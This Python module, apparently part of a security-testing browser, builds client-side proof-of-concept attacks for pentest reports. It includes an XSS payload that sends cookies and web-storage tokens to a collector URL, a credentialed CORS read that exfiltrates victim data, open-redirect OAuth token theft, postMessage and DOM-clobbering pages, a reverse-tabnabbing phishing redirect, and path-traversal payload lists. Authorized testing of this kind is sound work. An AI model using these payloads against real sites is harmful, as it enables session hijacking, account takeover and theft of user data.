#------------------------------------------------------------------------------
# Wyrm — wyrm/security/clientpoc.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""Client-side proof-of-concept generators for the report.

Once a client-side bug is *confirmed*, a pentest report needs a reproducible PoC that demonstrates the impact. These
build self-contained HTML/JS PoCs that send the stolen data to **your own out-of-band collector** (the Wyrm OOB
canary) — never a third party — so the finding shows real session/data theft. Every PoC is clearly labelled as a
proof of concept and is generated only for an authorized, in-scope engagement (the panel enforces the scope gate).

Pure string builders — no I/O — so they are fully unit-tested. The exfil endpoint is always the collector URL the
operator supplies (their canary), and the PoC is read-only proof: it reads cookies/tokens/responses to prove the
bug, it does not modify the target.
"""
from __future__ import annotations

from html import escape as _esc

_BANNER = "<!-- Wyrm proof-of-concept — authorized testing only. Exfiltrates to the operator's own OOB canary. -->"


def xss_exfil_poc(collector_url: str, target_url: str = "") -> dict:
    """XSS session-theft PoC. Returns ``{"js", "html"}``: a one-line JS payload to drop into a confirmed reflected/
    DOM XSS, and a full HTML page for a stored-XSS or attacker-hosted demo. When the XSS runs, the victim's
    ``document.cookie`` and web-storage tokens are sent to ``collector_url`` (your canary) — proof of account
    takeover. For the report only."""
    c = collector_url
    js = ("new Image().src=" + _js_str(c) +
          "+'?c='+encodeURIComponent(document.cookie)"
          "+'&ls='+encodeURIComponent(JSON.stringify(localStorage))"
          "+'&ss='+encodeURIComponent(JSON.stringify(sessionStorage));")
    tgt = f"<p>Target: {_esc(target_url)}</p>" if target_url else ""
    html = (f"<!DOCTYPE html>\n{_BANNER}\n<html><head><meta charset=utf-8>"
            "<title>Wyrm XSS PoC</title></head><body>"
            "<h3>XSS session-theft proof of concept</h3>" + tgt +
            "<p>When the confirmed XSS executes in the victim's authenticated session, their cookie and tokens are "
            "sent to the operator's canary.</p>"
            f"<script>{js}</script></body></html>\n")
    return {"js": js, "html": html}


def cors_read_poc(target_url: str, collector_url: str) -> str:
    """CORS cross-origin read PoC. When the target returns ``Access-Control-Allow-Origin: <attacker>`` with
    ``Allow-Credentials: true``, this attacker-hosted page fetches the victim's authenticated data from
    ``target_url`` and posts it to ``collector_url``. Proves cross-origin data theft."""
    return (f"<!DOCTYPE html>\n{_BANNER}\n<html><head><meta charset=utf-8><title>Wyrm CORS PoC</title></head>"
            "<body><h3>CORS cross-origin read proof of concept</h3>"
            f"<p>Reading <code>{_esc(target_url)}</code> with the victim's credentials.</p><script>\n"
            f"fetch({_js_str(target_url)},{{credentials:'include'}})\n"
            "  .then(function(r){return r.text();})\n"
            f"  .then(function(d){{new Image().src={_js_str(collector_url)}+'?data='+encodeURIComponent(d);}})\n"
            "  .catch(function(e){console.log('PoC error',e);});\n"
            "</script></body></html>\n")


def open_redirect_token_theft(base_url: str, param: str, collector_url: str) -> str:
    """Chain a confirmed open redirect into OAuth code/token theft: craft a URL that redirects the victim (and any
    code/token in the URL or Referer) to ``collector_url``. ``base_url`` is the vulnerable endpoint, ``param`` the
    redirect parameter proven to be attacker-controlled. Returns the crafted attack URL."""
    sep = "&" if "?" in base_url else "?"
    from urllib.parse import quote
    return f"{base_url}{sep}{param}={quote(collector_url, safe='')}"


def postmessage_poc(target_page_url: str, message: str, target_origin: str = "*") -> str:
    """postMessage source→sink PoC: an attacker-origin page that frames the target and sends it an attacker-
    controlled ``message``, driving a confirmed unsafe message handler (the source→sink). ``target_origin`` is the
    second arg to postMessage (use '*' only if the handler doesn't check origin — which is itself the bug)."""
    return (f"<!DOCTYPE html>\n{_BANNER}\n<html><head><meta charset=utf-8><title>Wyrm postMessage PoC</title></head>"
            "<body><h3>postMessage source&rarr;sink proof of concept</h3>"
            f"<iframe id=t src={_attr(target_page_url)} style='width:600px;height:300px'></iframe>\n<script>\n"
            "document.getElementById('t').addEventListener('load',function(){\n"
            f"  document.getElementById('t').contentWindow.postMessage({_js_str(message)},{_js_str(target_origin)});\n"
            "});\n</script></body></html>\n")


def dom_clobbering_poc(global_name: str, value_url: str = "https://evil.example/x") -> str:
    """DOM-clobbering PoC: inject named elements that clobber a JS global the app trusts. If the app reads
    ``window.<global_name>`` (or a nested ``config.url``) expecting a safe default, an attacker-controlled element
    overrides it — a path to DOM-XSS or config override via HTML injection (no script needed)."""
    g = _esc(global_name)
    return (f"<!DOCTYPE html>\n{_BANNER}\n<html><head><meta charset=utf-8><title>Wyrm DOM-clobbering PoC</title></head>"
            f"<body><h3>DOM-clobbering proof of concept (global <code>{g}</code>)</h3>"
            "<p>These injected elements override the global an unsafe app reads back:</p>"
            f"<a id={_attr(global_name)} href={_attr(value_url)}>clobber (simple)</a>\n"
            f"<form id={_attr(global_name)}><input name='url' value={_attr(value_url)}></form>\n"
            "<!-- window." + g + " now resolves to the element / its named children, not the app's default -->"
            "</body></html>\n")


def reverse_tabnabbing_poc(phishing_url: str) -> str:
    """Reverse-tabnabbing PoC: a target page that opens this page via a link without ``rel=noopener`` leaves
    ``window.opener`` writable, so this page can navigate the ORIGINAL tab to a phishing clone while the user looks
    at the new tab. Returns the attacker page that redirects the opener."""
    return (f"<!DOCTYPE html>\n{_BANNER}\n<html><head><meta charset=utf-8><title>Wyrm tabnabbing PoC</title></head>"
            "<body><h3>Reverse-tabnabbing proof of concept</h3>"
            "<p>If the target linked here without rel=noopener, the tab it came from is now being redirected.</p>"
            f"<script>if(window.opener){{try{{window.opener.location={_js_str(phishing_url)};}}catch(e){{}}}}</script>"
            "</body></html>\n")


def cspt_payloads(target_segment: str = "attacker-endpoint") -> list[str]:
    """Client-side path-traversal (CSPT) payloads: ``../`` sequences for a path parameter that front-end JS
    concatenates into an API URL, so the fetch is redirected to ``target_segment`` (e.g. an endpoint that reflects
    an attacker response into a sink). Varies depth and encoding the way browsers/JS normalise differently."""
    out = []
    for d in range(1, 6):
        out.append("../" * d + target_segment)
        out.append("..%2f" * d + target_segment)
        out.append("%2e%2e%2f" * d + target_segment)
    seen, uniq = set(), []
    for p in out:
        if p not in seen:
            seen.add(p)
            uniq.append(p)
    return uniq


# --- small JS/HTML literal helpers (kept local so the PoCs are self-contained and safely quoted) ---
def _js_str(s: str) -> str:
    """A safe single-quoted JavaScript string literal for an untrusted value."""
    return "'" + (s or "").replace("\\", "\\\\").replace("'", "\\'").replace("\n", "\\n").replace("<", "\\x3c") + "'"


def _attr(s: str) -> str:
    """A double-quoted HTML attribute value."""
    return '"' + _esc(s or "", quote=True) + '"'
